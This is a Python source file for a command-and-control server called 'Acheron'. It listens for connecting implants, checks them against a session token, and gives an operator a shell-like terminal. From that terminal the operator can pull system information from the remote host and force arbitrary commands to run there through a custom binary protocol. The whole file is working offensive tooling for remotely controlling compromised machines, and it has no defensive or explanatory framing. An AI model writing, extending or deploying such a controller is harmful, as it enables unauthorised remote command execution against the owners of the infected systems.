#!/usr/bin/env python3
import socket
import struct
import threading
import sys
import json
import os

# Universal Protocol Layout Matching Config Values
HEADER_FORMAT = "<IIII"
HEADER_SIZE = struct.calcsize(HEADER_FORMAT)

OP_HEARTBEAT  = 100
OP_SHELL_EXEC = 101
OP_SYS_INFO   = 102
OP_DISCONNECT = 999

class AcheronC2Server:
    def __init__(self, config_path="config.json"):
        self.load_configuration(config_path)
        self.active_session = None
        self.running = True

    def load_configuration(self, path):
        if not os.path.exists(path):
            print(f"[-] Profile Missing Error: Setup {path} prior to booting.")
            sys.exit(1)
        with open(path, 'r') as f:
            cfg = json.load(f)
        self.host = cfg["network"]["listener_host"]
        self.port = cfg["network"]["port"]
        self.token = cfg["security"]["session_token_id"]

    def calculate_checksum(self, data: bytes) -> int:
        return sum(data) & 0xFFFFFFFF

    def start(self):
        server_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        server_socket.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        try:
            server_socket.bind((self.host, self.port))
            server_socket.listen(10)
            print(f"[*] Acheron Server Core Bound to Port: {self.port} | Token Signature: {self.token}")
        except Exception as e:
            print(f"[-] Network Bind Error: {e}")
            sys.exit(1)

        threading.Thread(target=self.operator_terminal, daemon=True).start()

        while self.running:
            try:
                conn, addr = server_socket.accept()
                if self.active_session:
                    conn.close()
                    continue
                threading.Thread(target=self.ingress_pipeline, args=(conn, addr), daemon=True).start()
            except:
                break

    def ingress_pipeline(self, conn, addr):
        try:
            hdr = conn.recv(HEADER_SIZE)
            if len(hdr) < HEADER_SIZE: return
            sid, op, plen, chk = struct.unpack(HEADER_FORMAT, hdr)
            
            if sid != self.token:
                conn.close()
                return

            self.active_session = conn
            print(f"\n[+] Secured Handshake Established with Endpoint: {addr}")
            print("Acheron-Shell> ", end="", flush=True)

            while self.running:
                raw_header = conn.recv(HEADER_SIZE)
                if not raw_header: break
                _, top, tplen, _ = struct.unpack(HEADER_FORMAT, raw_header)
                
                payload = b""
                while len(payload) < tplen:
                    chunk = conn.recv(min(tplen - len(payload), 4096))
                    if not chunk: break
                    payload += chunk

                if top == OP_DISCONNECT: break
                print(f"\n[Data Payload Received]:\n{payload.decode('utf-8', errors='ignore')}")
                print("Acheron-Shell> ", end="", flush=True)
        except:
            pass
        finally:
            print("\n[-] Active Session Disconnected.")
            self.active_session = None
            conn.close()
            print("Acheron-Shell> ", end="", flush=True)

    def dispatch_payload(self, opcode, argument=""):
        if not self.active_session:
            print("[-] Error: Direct routing failed. No active target connection.")
            return
        payload_bytes = argument.encode('utf-8')
        header_bytes = struct.pack(HEADER_FORMAT, self.token, opcode, len(payload_bytes), self.calculate_checksum(payload_bytes))
        try:
            self.active_session.sendall(header_bytes + payload_bytes)
        except:
            print("[-] Network Pipe Write Drop Encountered.")

    def operator_terminal(self):
        while self.running:
            cmd = input("Acheron-Shell> ").strip()
            if not cmd: continue
            if cmd == "help":
                print("  info       - Gather basic remote environment specs\n  exec <cmd> - Force process execution natively\n  exit       - Terminate local socket structures")
            elif cmd == "info":
                self.dispatch_payload(OP_SYS_INFO)
            elif cmd.startswith("exec "):
                self.dispatch_payload(OP_SHELL_EXEC, cmd[5:])
            elif cmd == "exit":
                self.running = False
                if self.active_session: self.active_session.close()
                sys.exit(0)

if __name__ == "__main__":
    server = AcheronC2Server()
    server.start()

